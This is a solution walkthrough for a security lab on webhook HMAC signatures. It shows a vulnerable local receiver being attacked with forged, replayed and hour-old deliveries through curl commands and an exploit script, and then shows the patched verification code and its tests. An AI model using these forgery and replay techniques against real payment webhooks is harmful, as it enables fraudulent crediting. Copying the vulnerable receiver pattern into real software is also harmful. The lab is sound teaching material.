# Solution — Lab 11.2 Webhook signatures: forgery, replay and stale replay

> **Spoiler warning.** This is the full answer. Try both hints in [LAB.md](LAB.md) first.
> **Time to follow along:** 30–45 minutes.
> **Where to run it:** any terminal with Python 3 and `curl` (Linux, macOS, or `make lab-shell`). All commands run from
> `cd modules/11-api-microservices/labs/webhook-signature`. Standard library only (`hmac`, `hashlib`). Balances live in memory, so **restart the receiver to reset them to 0**.

---

## 1. The bug in one paragraph

`do_POST` in `vulnerable/server.py` credits `acct_1` for every `payment.succeeded` event it accepts, and it accepts far too much:

```python
sig_header = self.headers.get("Webhook-Signature")
if sig_header:                                            # BUG 1: optional verification
    parts = parse_sig_header(sig_header)
    signed = f"{parts.get('t', '')}.".encode() + body     # BUG 2: t never checked for freshness
    expected = hmac.new(SECRET, signed, hashlib.sha256).hexdigest()
    if parts.get("v1") != expected:                       # BUG 4: not constant-time
        return self._send(401, {"error": "bad signature"})
...
if event.get("type") == "payment.succeeded":              # BUG 3: no replay/idempotency check
```

(1) The signature is only checked **if the header is present**; leave it out and anything is trusted. (2) The timestamp `t` is inside the MAC but never compared with the clock, so a signed delivery is valid forever. (3) Nothing remembers which event ids were already processed, so the same signed delivery can be replayed any number of times. (4) The MAC comparison uses `!=` instead of a constant-time comparison. Bugs 1–3 each let an attacker credit money without paying.

## 2. Background you need

How the provider (`support/provider.py`, modelled on Stripe) signs each delivery:

```
 raw_body = {"id":"evt_…","type":"payment.succeeded","created":1798058455,"data":{"account":"acct_1","amount":50}}
 t        = 1798058455                      (unix seconds, when it was signed)
 v1       = hex( HMAC-SHA256( secret, "1798058455." + raw_body ) )

 POST /webhook
 Webhook-Signature: t=1798058455,v1=0504…9d29e
```

An HMAC proves exactly one thing: **someone holding the secret produced these exact bytes**. It does *not* prove:

| Property | What provides it | Vulnerable receiver |
|---|---|---|
| Authenticity (from the provider, unmodified) | HMAC, verified every time | only if the header is present |
| Freshness (sent recently) | `t` inside the MAC **and** compared with the clock | `t` never compared |
| Uniqueness (processed once) | replay cache / idempotency on the event id | none |

Module README: [section 10, Webhooks](../../README.md#10-webhooks).

## 3. Step-by-step walkthrough

### Step 1 — Start the vulnerable receiver

```bash
# dir: modules/11-api-microservices/labs/webhook-signature
python3 vulnerable/server.py 19202 &
PID=$!
curl -s localhost:19202/balance; echo
```

```
{"account": "acct_1", "balance": 0}
```

### Step 2 — When is the signature checked at all? (LAB step 1)

Read `do_POST` (quoted in section 1). The whole verification block is inside `if sig_header:`. So the receiver has three paths:

```
 header missing            ──► skip verification ──► credit         ← BUG 1
 header present, MAC bad   ──► 401
 header present, MAC good  ──► credit (any t, any number of times)  ← BUGS 2 and 3
```

### Step 3 — Forge: an unsigned event (LAB step 2)

```bash
curl -s localhost:19202/webhook -d '{"id":"evt_x","type":"payment.succeeded","data":{"account":"acct_1","amount":7}}'; echo
curl -s localhost:19202/balance; echo
```

```
{"status": "processed", "id": "evt_x"}
{"account": "acct_1", "balance": 7}
```

Money from nowhere. Now try a garbage signature:

```bash
curl -s localhost:19202/webhook -H "Webhook-Signature: t=1,v1=$(printf '0%.0s' $(seq 64))" \
     -d '{"id":"evt_y","type":"payment.succeeded","data":{"account":"acct_1","amount":7}}'; echo
```

```
{"error": "bad signature"}
```

**Why garbage fails but nothing succeeds:** with a header present, the code computes the real HMAC and the 64 zeros don't match. Without a header it never computes anything. This "verify only if present" pattern is very common, usually because someone made verification optional for local testing and it shipped.

### Step 4 — Replay: capture one genuine delivery and resend it (LAB step 3)

Play the honest provider: generate one real signed delivery and save the exact bytes and header (this is what an attacker would find in a proxy log, a debug log or a shared request bin):

```bash
S=/tmp/webhook-demo; mkdir -p $S
python3 -c '
import sys; sys.path.insert(0,"support"); import provider
b,h=provider.delivery(provider.make_event(amount=50))
open(sys.argv[1]+"/body.json","wb").write(b); print(h["Webhook-Signature"])' $S > $S/sig.txt
cat $S/body.json; echo; cat $S/sig.txt
```

```
{"id":"evt_f572c53571ca4b7d","type":"payment.succeeded","created":1798058455,"data":{"account":"acct_1","amount":50}}
t=1798058455,v1=050450c709c47b6dc63db9d23717b5d7860650683e1cfa4b647704560349d29e
```

Check that you understand the signature by recomputing it yourself (we're the provider here, so we know the secret):

```bash
python3 -c '
import hmac,hashlib,sys; sys.path.insert(0,"support"); import provider
b=open(sys.argv[1]+"/body.json","rb").read(); sig=open(sys.argv[1]+"/sig.txt").read().strip()
t=sig.split(",")[0][2:]; print("signed string starts:", (t+".").encode()+b[:30])
print("recomputed v1:", hmac.new(provider.CURRENT_SECRET,(t+".").encode()+b,hashlib.sha256).hexdigest())' $S
```

```
signed string starts: b'1798058455.{"id":"evt_f572c53571ca4b7d","'
recomputed v1: 050450c709c47b6dc63db9d23717b5d7860650683e1cfa4b647704560349d29e
```

Same value. Now deliver it once (the real payment) and then twice more (the attacker's replays). `--data-binary @file` sends the bytes exactly as saved; that matters because the MAC covers the raw bytes:

```bash
SIG=$(cat $S/sig.txt)
for i in 1 2 3; do
  curl -s localhost:19202/webhook -H "Webhook-Signature: $SIG" -H 'Content-Type: application/json' --data-binary @$S/body.json; echo
done
curl -s localhost:19202/balance; echo
```

```
{"status": "processed", "id": "evt_f572c53571ca4b7d"}
{"status": "processed", "id": "evt_f572c53571ca4b7d"}
{"status": "processed", "id": "evt_f572c53571ca4b7d"}
{"account": "acct_1", "balance": 157}
```

7 from step 3 + 3 × 50 = 157. One payment of 50, credited three times. **What the signature proves:** these bytes came from the provider. **What it doesn't prove:** that this is the first time you've seen them.

Stop the server:

```bash
kill $PID
```

### Step 5 — Run all three exploit modes against fresh vulnerable receivers (LAB steps 2–4)

```bash
for m in forge replay stale; do
  python3 vulnerable/server.py 19202 & PID=$!; sleep 0.6
  python3 exploit/exploit.py 19202 $m; echo "exit code: $?"
  kill $PID; wait $PID 2>/dev/null
done
```

```
unsigned forged event        -> HTTP 200 {'status': 'processed', 'id': 'evt_attacker_0001'}
forged event, garbage sig    -> HTTP 401 {'error': 'bad signature'}
EXPLOIT SUCCEEDED: forged event: acct_1 credited 1000000 with no matching payment
exit code: 0
provider's genuine delivery   -> HTTP 200 {'status': 'processed', 'id': 'evt_674f3e66a0194688'}; balance=50
replay #1 of captured bytes -> HTTP 200 {'status': 'processed', 'id': 'evt_674f3e66a0194688'}
replay #2 of captured bytes -> HTTP 200 {'status': 'processed', 'id': 'evt_674f3e66a0194688'}
replay #3 of captured bytes -> HTTP 200 {'status': 'processed', 'id': 'evt_674f3e66a0194688'}
EXPLOIT SUCCEEDED: replayed signed delivery: acct_1 credited 150 with no matching payment
exit code: 0
captured delivery, signed at t=1798054857: t=1798054857,v1=5ea67ad6d2f30497d4f1bdd2...
replay of hour-old capture     -> HTTP 200 {'status': 'processed', 'id': 'evt_a0631d87c38b4538'}
EXPLOIT SUCCEEDED: hour-old signed delivery: acct_1 credited 50 with no matching payment
exit code: 0
```

**Stale (LAB step 4):** the delivery was signed with `t = now - 3600`. The timestamp *is* inside the MAC, so the attacker can't change it, but the receiver never compares it with the clock, so an hour-old (or year-old) capture is as good as new. Being "inside the MAC" only protects a field from modification; a check still has to *use* it. The exploit sends it to a freshly started receiver on purpose: even a replay cache wouldn't help there, because it's empty after a restart. Only the timestamp check can stop this one.

### Step 6 — The patched receiver, by hand (LAB step 5)

```bash
python3 patched/server.py 19202 & PID=$!; sleep 0.7
curl -s -w ' %{http_code}\n' localhost:19202/webhook -d '{"id":"evt_x","type":"payment.succeeded","data":{"account":"acct_1","amount":7}}'
```

```
{"error": "missing signature"} 401
```

A fresh genuine delivery (regenerate it, because the one from step 4 is now older than 5 minutes), then two replays:

```bash
python3 -c '
import sys; sys.path.insert(0,"support"); import provider
b,h=provider.delivery(provider.make_event(amount=50))
open(sys.argv[1]+"/body.json","wb").write(b); print(h["Webhook-Signature"])' $S > $S/sig.txt
SIG=$(cat $S/sig.txt)
for i in 1 2 3; do curl -s -w ' %{http_code}\n' localhost:19202/webhook -H "Webhook-Signature: $SIG" --data-binary @$S/body.json; done
curl -s localhost:19202/balance; echo
```

```
{"status": "processed", "id": "evt_5c3b0af23f8c47a8"} 200
{"status": "duplicate ignored", "id": "evt_5c3b0af23f8c47a8"} 200
{"status": "duplicate ignored", "id": "evt_5c3b0af23f8c47a8"} 200
{"account": "acct_1", "balance": 50}
```

Credited once. Duplicates get **200**, not an error: the real provider retries on non-2xx, so an error would cause an endless retry loop for legitimate duplicate deliveries (which providers send routinely).

Tampering attempts:

```bash
T=${SIG%%,*}; V=${SIG#*,}; OLD=$(( ${T#t=} - 3600 ))
# change t (keep the old v1)
curl -s -w ' %{http_code}\n' localhost:19202/webhook -H "Webhook-Signature: t=$OLD,$V" --data-binary @$S/body.json
# a v1 that isn't 64 hex chars
curl -s -w ' %{http_code}\n' localhost:19202/webhook -H "Webhook-Signature: $T,v1=abc" --data-binary @$S/body.json
# change the amount in the body (keep the original header)
sed 's/"amount":50/"amount":5000/' $S/body.json > $S/body2.json
curl -s -w ' %{http_code}\n' localhost:19202/webhook -H "Webhook-Signature: $SIG" --data-binary @$S/body2.json
```

```
{"error": "timestamp outside tolerance"} 401
{"error": "malformed signature header"} 401
{"error": "bad signature"} 401
```

And a genuinely signed but hour-old delivery:

```bash
python3 -c '
import sys,time; sys.path.insert(0,"support"); import provider
b,h=provider.delivery(provider.make_event(amount=50, created=int(time.time())-3600))
open(sys.argv[1]+"/old.json","wb").write(b); print(h["Webhook-Signature"])' $S > $S/oldsig.txt
curl -s -w ' %{http_code}\n' localhost:19202/webhook -H "Webhook-Signature: $(cat $S/oldsig.txt)" --data-binary @$S/old.json
kill $PID; wait $PID 2>/dev/null
```

```
{"error": "timestamp outside tolerance"} 401
```

### Step 7 — Exploit modes and functional check against fresh patched receivers

```bash
for m in forge replay stale --legit; do
  python3 patched/server.py 19202 & PID=$!; sleep 0.6
  python3 exploit/exploit.py 19202 $m; echo "exit code: $?"
  kill $PID; wait $PID 2>/dev/null
done
```

```
unsigned forged event        -> HTTP 401 {'error': 'missing signature'}
forged event, garbage sig    -> HTTP 401 {'error': 'bad signature'}
EXPLOIT FAILED: forged event was rejected or ignored
exit code: 1
provider's genuine delivery   -> HTTP 200 {'status': 'processed', 'id': 'evt_803716682dff4282'}; balance=50
replay #1 of captured bytes -> HTTP 200 {'status': 'duplicate ignored', 'id': 'evt_803716682dff4282'}
replay #2 of captured bytes -> HTTP 200 {'status': 'duplicate ignored', 'id': 'evt_803716682dff4282'}
replay #3 of captured bytes -> HTTP 200 {'status': 'duplicate ignored', 'id': 'evt_803716682dff4282'}
EXPLOIT FAILED: replayed signed delivery was rejected or ignored
exit code: 1
captured delivery, signed at t=1798054872: t=1798054872,v1=eb8c167154fa10adf4ab2203...
replay of hour-old capture     -> HTTP 401 {'error': 'timestamp outside tolerance'}
EXPLOIT FAILED: hour-old signed delivery was rejected or ignored
exit code: 1
current secret               -> HTTP 200 {'status': 'processed', 'id': 'evt_2f17ceb25b604b40'} balance=10 ok
previous secret (rotation)   -> HTTP 200 {'status': 'processed', 'id': 'evt_4b9faf5482184df5'} balance=30 ok
both secrets in one header   -> HTTP 200 {'status': 'processed', 'id': 'evt_b831e79afea34685'} balance=35 ok
tampered body                -> HTTP 401 {'error': 'bad signature'} balance=35 ok
LEGIT OK
exit code: 0
```

The functional check covers **key rotation**: a delivery signed only with the previous secret is accepted, and so is a header with two `v1=` entries where the first is signed with a brand-new secret the receiver doesn't have yet.

## 4. The exploit, explained line by line

From `exploit/exploit.py`:

```python
import provider  # noqa: E402  (used ONLY to play the honest provider)
```
The exploit imports the provider module to *generate legitimate traffic* that an attacker could have captured. The attack code itself never signs anything with the secret.

```python
def forge(port):
    event = {"id": "evt_attacker_0001", "type": "payment.succeeded", ...,
             "data": {"account": "acct_1", "amount": 1_000_000}}
    code, resp = post(port, body, {"Content-Type": "application/json"})
    ...
    code, resp = post(port, body, {..., "Webhook-Signature": f"t={int(time.time())},v1={'0' * 64}"})
```
Forge: a self-written event, first with no header (bug 1), then with a garbage header (to show verification *does* run when the header exists).

```python
def replay(port):
    body, headers = provider.delivery(provider.make_event(amount=50))
    code, resp = post(port, body, headers)                     # the real, paid delivery
    ...
    for i in range(3):                                         # attacker replays captured bytes
        code, resp = post(port, body, headers)
```
Replay: one genuine delivery (a real payment of 50), then the identical bytes and headers three more times (bug 3). It checks the genuine one was processed exactly once first; otherwise it exits 2 ("precondition failed").

```python
def stale(port):
    an_hour_ago = int(time.time()) - 3600
    body, headers = provider.delivery(provider.make_event(amount=50, created=an_hour_ago))
```
Stale: a genuine delivery signed an hour ago, sent to a fresh receiver whose replay cache is empty (bug 2).

```python
def verdict(gained, what):
    if gained > 0:
        print(f"EXPLOIT SUCCEEDED: ...")
```
Success is measured by the balance going up with no corresponding new payment.

## 5. The fix, explained

```diff
-from provider import CURRENT_SECRET as SECRET
+from provider import CURRENT_SECRET, PREVIOUS_SECRET
+SECRETS = [CURRENT_SECRET, PREVIOUS_SECRET]
+TOLERANCE = 300                 # seconds
+REPLAY_TTL = 2 * TOLERANCE      # must be >= the tolerance window (plus clock skew)
+MAX_BODY = 64 * 1024

+def verify(headers, body, now):
+    h = headers.get("Webhook-Signature")
+    if not h or len(h) > 1024:
+        return "missing signature"                           # (1) REQUIRED, bounded
+    ts, sigs = None, []
+    for part in h.split(","):
+        k, _, v = part.strip().partition("=")
+        if k == "t" and v.isdigit() and len(v) <= 12:
+            ts = int(v)
+        elif k == "v1" and len(v) == 64:
+            sigs.append(v)                                   #     ALL v1 entries, not just one
+    if ts is None or not sigs:
+        return "malformed signature header"
+    if abs(now - ts) > TOLERANCE:
+        return "timestamp outside tolerance"                 # (2) freshness
+    signed = f"{ts}.".encode() + body                        #     raw bytes, never re-serialized JSON
+    for secret in SECRETS:                                   # (3) every active secret
+        expected = hmac.new(secret, signed, hashlib.sha256).hexdigest()
+        for s in sigs:
+            if hmac.compare_digest(expected, s):             #     constant time
+                return None
+    return "bad signature"

 # do_POST
-        sig_header = self.headers.get("Webhook-Signature")
-        if sig_header:                                            # BUG 1: optional verification
-            ...
+        if n > MAX_BODY:
+            return self._send(413, {"error": "too large"})
+        err = verify(self.headers, body, now)
+        if err:
+            return self._send(401, {"error": err})
         event = json.loads(body)
+        eid = event.get("id")
+        if not isinstance(eid, str) or not eid:
+            return self._send(400, {"error": "missing event id"})
+        if not REPLAY.claim(eid, now):                            # (4) uniqueness
+            return self._send(200, {"status": "duplicate ignored", "id": eid})
         if event.get("type") == "payment.succeeded":
```

Why each change closes the hole:

1. **Signature required.** No header → 401. Fail closed. This alone kills the forge attack.
2. **Freshness:** `|now - t| ≤ 300`. Because `t` is inside the MAC, the attacker can't move it forward without breaking the signature, so a capture is useless after 5 minutes. Kills the stale attack, even after a restart.
3. **HMAC over the raw bytes**, compared with `hmac.compare_digest` against every active secret and every `v1` entry. Raw bytes matter: re-serializing parsed JSON can change whitespace or key order and break (or, worse, confuse) verification. Multiple secrets and multiple `v1` values make **rotation** possible without dropping deliveries. `compare_digest` fixes bug 4's timing side channel.
4. **Replay cache:** after verification, atomically claim the event id. The id is inside the signed body, so the attacker can't change it to dodge the cache. Kills the replay attack.
5. **Why both 2 and 4 (Hint 2):** the cache alone must remember ids forever and is empty after a restart or on another replica; the timestamp alone allows unlimited replays for 5 minutes. Together, the cache only needs to remember ids for the tolerance window (`REPLAY_TTL = 600` covers 300 s plus skew), and anything older is rejected by the clock.
6. **Bounds:** body ≤ 64 KB, header ≤ 1 KB, `t` ≤ 12 digits, `v1` exactly 64 chars. Cheap input validation before any crypto.

**What it still does NOT cover:**
- **The replay cache is per process.** With several replicas, or right after a restart, a replay *within* the 5-minute window to a different instance succeeds. Use a shared store (`SET evt:<id> 1 NX EX 600` in Redis), or better, a `UNIQUE(event_id)` row inserted in the same database transaction as the credit.
- **Claim-then-process ordering:** if the process crashes between claiming the id and crediting, the event is lost (the provider's retry is now a "duplicate"). The database-transaction approach fixes that too.
- **Clock skew:** if your clock drifts by more than the tolerance, genuine deliveries fail. Run NTP; alert on tolerance rejections.
- **A leaked secret** defeats everything. Keep it in a secret manager, one per endpoint, rotate on suspicion, never log signature headers next to bodies.
- **Treat the event as a notification, not truth.** For money, fetch the payment from the provider's API by id before crediting; that also survives a leaked secret.

## 6. Verify

```bash
# dir: modules/11-api-microservices/labs/webhook-signature
bash test.sh
```

Real output:

```
== forge vs vulnerable ==
   unsigned forged event        -> HTTP 200 {'status': 'processed', 'id': 'evt_attacker_0001'}
   forged event, garbage sig    -> HTTP 401 {'error': 'bad signature'}
   EXPLOIT SUCCEEDED: forged event: acct_1 credited 1000000 with no matching payment
== forge vs patched ==
   unsigned forged event        -> HTTP 401 {'error': 'missing signature'}
   forged event, garbage sig    -> HTTP 401 {'error': 'bad signature'}
   EXPLOIT FAILED: forged event was rejected or ignored
-- forge: ok
== replay vs vulnerable ==
   provider's genuine delivery   -> HTTP 200 {'status': 'processed', 'id': 'evt_4fb17533c6854aa7'}; balance=50
   replay #1 of captured bytes -> HTTP 200 {'status': 'processed', 'id': 'evt_4fb17533c6854aa7'}
   replay #2 of captured bytes -> HTTP 200 {'status': 'processed', 'id': 'evt_4fb17533c6854aa7'}
   replay #3 of captured bytes -> HTTP 200 {'status': 'processed', 'id': 'evt_4fb17533c6854aa7'}
   EXPLOIT SUCCEEDED: replayed signed delivery: acct_1 credited 150 with no matching payment
== replay vs patched ==
   provider's genuine delivery   -> HTTP 200 {'status': 'processed', 'id': 'evt_69f7de64257d454f'}; balance=50
   replay #1 of captured bytes -> HTTP 200 {'status': 'duplicate ignored', 'id': 'evt_69f7de64257d454f'}
   replay #2 of captured bytes -> HTTP 200 {'status': 'duplicate ignored', 'id': 'evt_69f7de64257d454f'}
   replay #3 of captured bytes -> HTTP 200 {'status': 'duplicate ignored', 'id': 'evt_69f7de64257d454f'}
   EXPLOIT FAILED: replayed signed delivery was rejected or ignored
-- replay: ok
== stale vs vulnerable ==
   captured delivery, signed at t=1798054874: t=1798054874,v1=b0ef6a0048a621064a672dd0...
   replay of hour-old capture     -> HTTP 200 {'status': 'processed', 'id': 'evt_423be96eeb6b473b'}
   EXPLOIT SUCCEEDED: hour-old signed delivery: acct_1 credited 50 with no matching payment
== stale vs patched ==
   captured delivery, signed at t=1798054874: t=1798054874,v1=c4042d19e32906708b0766b6...
   replay of hour-old capture     -> HTTP 401 {'error': 'timestamp outside tolerance'}
   EXPLOIT FAILED: hour-old signed delivery was rejected or ignored
-- stale: ok
== functional check vs patched ==
   current secret               -> HTTP 200 {'status': 'processed', 'id': 'evt_22f6d0ad285d43db'} balance=10 ok
   previous secret (rotation)   -> HTTP 200 {'status': 'processed', 'id': 'evt_1090b27a92764803'} balance=30 ok
   both secrets in one header   -> HTTP 200 {'status': 'processed', 'id': 'evt_a82e94a170444ee5'} balance=35 ok
   tampered body                -> HTTP 401 {'error': 'bad signature'} balance=35 ok
   LEGIT OK
PASS: forge, replay and stale replay succeed on vulnerable, fail on patched
```

`test.sh` starts a fresh receiver for every run, which is what makes the stale test meaningful (empty replay cache).

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| A genuine delivery you saved earlier now gets `timestamp outside tolerance` | It's more than 5 minutes old. | Regenerate it with `provider.delivery(...)` right before sending. |
| Your hand-sent genuine delivery gets `bad signature` | `curl -d` strips newlines and may alter bytes; or you edited the file. | Use `--data-binary @file` and send the bytes exactly as the provider produced them. |
| The exploit prints `precondition failed` and exits 2 | The receiver's balance wasn't 0 at the start (you reused a server). | Restart the receiver before each exploit run, as `test.sh` does. |
| Your patch rejects the `previous secret (rotation)` check | You only verify against the current secret. | Loop over all active secrets. |
| Your patch rejects `both secrets in one header` | You parse the header into a dict, so the second `v1=` overwrites the first (exactly what the vulnerable `parse_sig_header` does). | Collect **all** `v1` values into a list. |
| Your patch returns 4xx for duplicates and the real provider keeps retrying | Providers retry non-2xx responses. | Return 200 with "duplicate ignored". |
| `Address already in use` | Earlier receiver still on 19202. | `kill $PID` or find it with `ps aux \| grep server.py`. |

## 8. Check your understanding

1. The timestamp is part of the signed string in the vulnerable receiver. Why didn't that stop the stale replay?
<details><summary>Answer</summary>
Signing `t` only prevents changing it. The receiver never compares `t` with the current time, so an hour-old (correctly signed) `t` is accepted. Integrity of a field is useless unless some check relies on its value.
</details>

2. Why do you need *both* a timestamp tolerance and a replay cache?
<details><summary>Answer</summary>
The tolerance alone allows unlimited replays during the 5-minute window. The cache alone must remember every id forever and fails after a restart or on a different replica. Together, the cache only needs to cover the tolerance window, and anything older is rejected by the clock regardless of cache state.
</details>

3. Why must the HMAC be computed over the raw request bytes, not over `json.dumps(json.loads(body))`?
<details><summary>Answer</summary>
The provider signed specific bytes. Parsing and re-serializing can change whitespace, key order, number formatting or unicode escaping, so the MAC would fail for genuine deliveries. Worse, verifying one representation while processing another opens the door to parser-differential tricks (e.g. duplicate keys).
</details>

4. How does accepting multiple `v1=` entries and multiple secrets enable key rotation?
<details><summary>Answer</summary>
During rotation the provider signs each delivery with both the old and new secret (two `v1=` entries), and the receiver accepts a match against any active secret. You can deploy the new secret to the receiver, then switch the provider, then retire the old secret, without a moment where deliveries fail.
</details>

5. Why does the patched receiver answer duplicates with HTTP 200 instead of 409?
<details><summary>Answer</summary>
Providers retry deliveries that don't get a 2xx, and they legitimately send duplicates (at-least-once delivery). A 409 would make the provider keep retrying an event you already processed. Responding 200 tells it "received" while the cache makes sure the event is processed only once.
</details>
